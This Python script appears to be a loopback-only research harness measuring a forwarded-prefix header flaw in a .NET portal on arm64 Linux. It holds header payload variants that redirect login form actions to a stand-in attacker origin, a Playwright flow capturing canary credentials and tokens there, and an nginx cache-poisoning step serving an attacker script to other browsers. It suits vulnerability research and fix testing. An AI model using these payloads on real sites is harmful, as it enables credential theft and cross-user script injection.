#!/usr/bin/env python3
"""CELL-W16 round-3 Linux arm64 (AArch64) breadth arm -- Playwright only, inert, loopback.

Round-2 measured Linux x64, Windows x64 and macOS arm64; the remaining Linux architecture gap
is aarch64 (the shape of Graviton / Ampere-class fleets). GitHub's public arm64 runner has no
Google Chrome build, so this arm uses Playwright's Chromium and WebKit builds. It measures the
same shipped-runtime URL-authority effect through a stock nginx edge cache, the browser
variant consequence (credential + token POST at the framework-chosen authority), and the
cross-user cache carrier with a real arm64 browser executing the cached attacker script.

Usage: python arm64_arms.py <path-to-ContosoPortal.dll>
"""
import hashlib
import json
import os
import subprocess
import sys
import tempfile
import time
import urllib.request

from playwright.sync_api import sync_playwright

HERE = os.path.dirname(os.path.abspath(__file__))
HOSTILE = "//127.0.0.1:5399"
ATTACKER = "http://127.0.0.1:5399"
API = "http://127.0.0.1:5311"
UNTRUSTED = "http://127.0.0.1:5312"
NAIVE = "http://127.0.0.1:5313"
STRONG = "http://127.0.0.1:5316"
EDGE_CACHE = "http://127.0.0.1:8082"
VARIANTS = {"V1": "//127.0.0.1:5399", "V2": "/%5C127.0.0.1:5399",
            "V3": "/%2F%2F127.0.0.1:5399", "V4": "/%09/127.0.0.1:5399"}
STATE_DIR = os.path.join(tempfile.gettempdir(), "cellw16r3-arm64-state")
PROCS = []


def log(key, value=""):
    print("ARM64_R3_%s=%s" % (key, value), flush=True)


def log_json(key, obj):
    log(key, json.dumps(obj, sort_keys=True))


def http_get(url, timeout=6, headers=None):
    req = urllib.request.Request(url, headers=headers or {})
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return r.status, r.read().decode("utf-8", "replace"), dict(r.headers)


def wait_health(url, timeout=180):
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            s, b, _ = http_get(url + "/health", timeout=2)
            if s == 200 and b.strip() == "ok":
                return True
        except Exception:
            pass
        time.sleep(1)
    return False


def start_app(dll, port, replica, trust, fix):
    env = os.environ.copy()
    env.update({"PORT": str(port), "REPLICA": replica, "TRUST": trust, "FIX": fix,
                "STATE_DIR": STATE_DIR, "DOTNET_CLI_TELEMETRY_OPTOUT": "1",
                "DOTNET_NOLOGO": "1", "SERVICE": ""})
    lf = open(os.path.join(tempfile.gettempdir(), "arm64-app-%s.log" % port), "w")
    dll_abs = os.path.abspath(dll)
    PROCS.append(subprocess.Popen(["dotnet", dll_abs], env=env, cwd=os.path.dirname(dll_abs),
                                  stdout=lf, stderr=subprocess.STDOUT))


def start_attacker():
    PROCS.append(subprocess.Popen(
        [sys.executable, os.path.join(HERE, "attacker_origin_r3.py"), "5399"],
        stdout=open(os.path.join(tempfile.gettempdir(), "arm64-attacker.log"), "w"),
        stderr=subprocess.STDOUT))


def start_edge(port, upstream):
    conf = os.path.join(tempfile.gettempdir(), "arm64-nginx-%d.conf" % port)
    root = os.path.join(tempfile.gettempdir(), "arm64-nginx-%d" % port)
    os.makedirs(root, exist_ok=True)
    with open(conf, "w") as f:
        f.write(f"""
worker_processes 1;
pid {root}/nginx.pid;
error_log {root}/error.log warn;
events {{ worker_connections 256; }}
http {{
  access_log {root}/access.log;
  client_body_temp_path {root}/cb;
  proxy_temp_path {root}/pt;
  proxy_cache_path {root}/cache levels=1:2 keys_zone=a64:10m inactive=30m use_temp_path=off;
  server {{
    listen 127.0.0.1:{port};
    add_header X-Cache-Status $upstream_cache_status always;
    location / {{
      proxy_cache a64;
      proxy_cache_valid 200 10m;
      proxy_cache_key "$scheme$host:$server_port$request_uri";
      proxy_pass {upstream};
      proxy_set_header Host $host;
    }}
  }}
}}
""")
    PROCS.append(subprocess.Popen(["nginx", "-c", conf, "-p", root + "/",
                                   "-g", "daemon off;"],
                                  stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL))
    return root


def attacker_summary():
    try:
        _, body, _ = http_get(ATTACKER + "/summary", timeout=5)
        return json.loads(body)
    except Exception as e:
        return {"error": repr(e), "exfils": [], "logins": []}


def read_urls(base, headers=None):
    try:
        _, body, hdrs = http_get(base + "/urls", timeout=10, headers=headers)
        out = {"replica": hdrs.get("X-Replica")}
        for ln in body.splitlines():
            if "=" in ln:
                k, v = ln.split("=", 1)
                out[k.strip()] = v.strip()
        return out
    except Exception as e:
        return {"error": repr(e)[:200]}


def browser_capture_urls(base, variant_id):
    """Playwright Chromium: hostile-header page in the app origin; read the framework-rendered
    form action from the DOM and let the browser submit credentials to the resolved authority."""
    raw = VARIANTS[variant_id]
    out = {"variant": variant_id, "base": base}
    with sync_playwright() as p:
        b = p.chromium.launch()
        ctx = b.new_context(extra_http_headers={"X-Forwarded-Prefix": raw})
        page = ctx.new_page()
        try:
            before = len(attacker_summary().get("logins") or [])
            page.goto(base + "/Account/Login", timeout=30000)
            out["action_attr"] = page.eval_on_selector("#loginForm", "e => e.getAttribute('action')")
            out["action_prop"] = page.eval_on_selector("#loginForm", "e => e.action")
            out["dom_token_sha256"] = page.eval_on_selector(
                "input[name=__RequestVerificationToken]",
                "e => crypto.subtle.digest('SHA-256', new TextEncoder().encode(e.value)).then(b => Array.from(new Uint8Array(b)).map(x => x.toString(16).padStart(2,'0')).join(''))")
            page.fill("#username", "victim")
            page.fill("#password", "INERT-CANARY-PASSWORD-123")
            try:
                page.click("#signin")
                page.wait_for_timeout(1500)
            except Exception:
                pass
            out["url_after_submit"] = page.url
            logins = (attacker_summary().get("logins") or [])[before:]
            if logins:
                e = logins[-1]
                out.update({"attacker_received": True, "username": e.get("username"),
                            "token_len": e.get("token_len"), "body_len": e.get("body_len"),
                            "token_hash_match": e.get("token_sha256") == out.get("dom_token_sha256")})
            else:
                out["attacker_received"] = False
        except Exception as e:
            out["error"] = repr(e)[:300]
        finally:
            try:
                ctx.close()
                b.close()
            except Exception:
                pass
    return out


def carrier_victim(engine):
    """Victim browser (no header of its own) loads the already-poisoned cached page and the
    cached attacker script executes in the application origin (arm64 engine)."""
    out = {"engine": engine}
    with sync_playwright() as p:
        launcher = {"chromium": p.chromium, "webkit": p.webkit}[engine]
        try:
            b = launcher.launch()
        except Exception as e:
            out["unavailable"] = repr(e)[:200]
            return out
        ctx = b.new_context()
        page = ctx.new_page()
        try:
            page.goto(EDGE_CACHE + "/Account/Login", timeout=30000)
            page.fill("#username", "victim")
            page.fill("#password", "INERT-CANARY-PASSWORD-123")
            page.click("#signin")
            page.wait_for_url(__import__("re").compile(r"/Portal"), timeout=25000)
            before = len(attacker_summary().get("exfils") or [])
            page.goto(EDGE_CACHE + "/", timeout=30000)
            out["page_url"] = page.url
            out["script_src"] = page.evaluate(
                "(function(){ var s=document.querySelectorAll('script[src]'); for (var i=0;i<s.length;i++){ if (s[i].src.indexOf('5399')>=0) return s[i].src; } return null; })()")
            exfil = None
            deadline = time.time() + 40
            while time.time() < deadline:
                ex = (attacker_summary().get("exfils") or [])[before:]
                if ex:
                    exfil = ex[-1]
                    break
                time.sleep(0.7)
            out["exfil"] = bool(exfil)
            out["whoami"] = ((exfil or {}).get("payload") or {}).get("whoami")
            out["jsCanary"] = ((exfil or {}).get("payload") or {}).get("jsCanary")
        except Exception as e:
            out["error"] = repr(e)[:300]
        finally:
            try:
                ctx.close()
                b.close()
            except Exception:
                pass
    return out


def main():
    dll = sys.argv[1]
    os.makedirs(STATE_DIR, exist_ok=True)
    start_app(dll, 5311, "app-1", "loopback", "")
    assert wait_health(API), "app 5311 failed"
    start_app(dll, 5312, "untrusted", "untrusted", "")
    start_app(dll, 5313, "fix-naive", "loopback", "naive")
    start_app(dll, 5316, "fix-strong", "loopback", "strong")
    start_attacker()
    assert wait_health(ATTACKER), "attacker origin failed"
    for u in (UNTRUSTED, NAIVE, STRONG):
        wait_health(u, timeout=120)
    nginx_root = start_edge(8082, "http://127.0.0.1:5311")
    assert wait_health(EDGE_CACHE), "edge cache failed"

    try:
        _, ids, _ = http_get(API + "/ids")
        for ln in ids.splitlines():
            if "=" in ln and ln.split("=")[0] in ("Framework", "OS", "OSArch", "ProcessArch", "Replica"):
                log("RUNTIME_" + ln.split("=")[0].upper(), ln.split("=", 1)[1])
    except Exception as e:
        log("RUNTIME_ERROR", repr(e)[:200])

    for vid, raw in VARIANTS.items():
        log_json("VARIANT_%s" % vid, {
            "raw": raw,
            "trusted_PathBase": read_urls(API, {"X-Forwarded-Prefix": raw}).get("PathBase"),
            "trusted_Content": read_urls(API, {"X-Forwarded-Prefix": raw}).get("Content"),
            "naive_fix_PathBase": read_urls(NAIVE, {"X-Forwarded-Prefix": raw}).get("PathBase"),
            "strong_fix_PathBase": read_urls(STRONG, {"X-Forwarded-Prefix": raw}).get("PathBase")})

    for vid in ("V1", "V2", "V4"):
        log_json("BROWSER_%s_STOCK" % vid, browser_capture_urls(API, vid))
    for vid in ("V1", "V2"):
        log_json("BROWSER_%s_NAIVE_FIX" % vid, browser_capture_urls(NAIVE, vid))
        log_json("BROWSER_%s_STRONG_FIX" % vid, browser_capture_urls(STRONG, vid))
    log_json("BROWSER_V1_UNTRUSTED_PEER", browser_capture_urls(UNTRUSTED, "V1"))

    # cross-user carrier: one attacker request poisons the stock edge cache, two arm64 engine
    # victims (Chromium, WebKit) that never send the header get the cached hostile page.
    try:
        status, body, hdrs = http_get(EDGE_CACHE + "/", headers={"X-Forwarded-Prefix": VARIANTS["V1"]})
        log_json("CARRIER_POISON", {"cache": hdrs.get("X-Cache-Status"),
                                    "hostile": "//127.0.0.1:5399" in body,
                                    "vary": hdrs.get("Vary")})
        status2, body2, hdrs2 = http_get(EDGE_CACHE + "/")
        log_json("CARRIER_VICTIM_FETCH", {"cache": hdrs2.get("X-Cache-Status"),
                                          "hostile": "//127.0.0.1:5399" in body2})
        log("CARRIER_RESULT", "TWO_TIER_POISON_MEASURED" if hdrs.get("X-Cache-Status") == "MISS"
            and hdrs2.get("X-Cache-Status") == "HIT" and "//127.0.0.1:5399" in body2 else "FAILED")
    except Exception as e:
        log("CARRIER_ERROR", repr(e)[:200])
    log_json("FLEET_CHROMIUM", carrier_victim("chromium"))
    log_json("FLEET_WEBKIT", carrier_victim("webkit"))
    log("RESULT", "LINUX_ARM64_R3_EFFECT_MEASURED")
    for p in PROCS:
        try:
            p.terminate()
        except Exception:
            pass


if __name__ == "__main__":
    main()
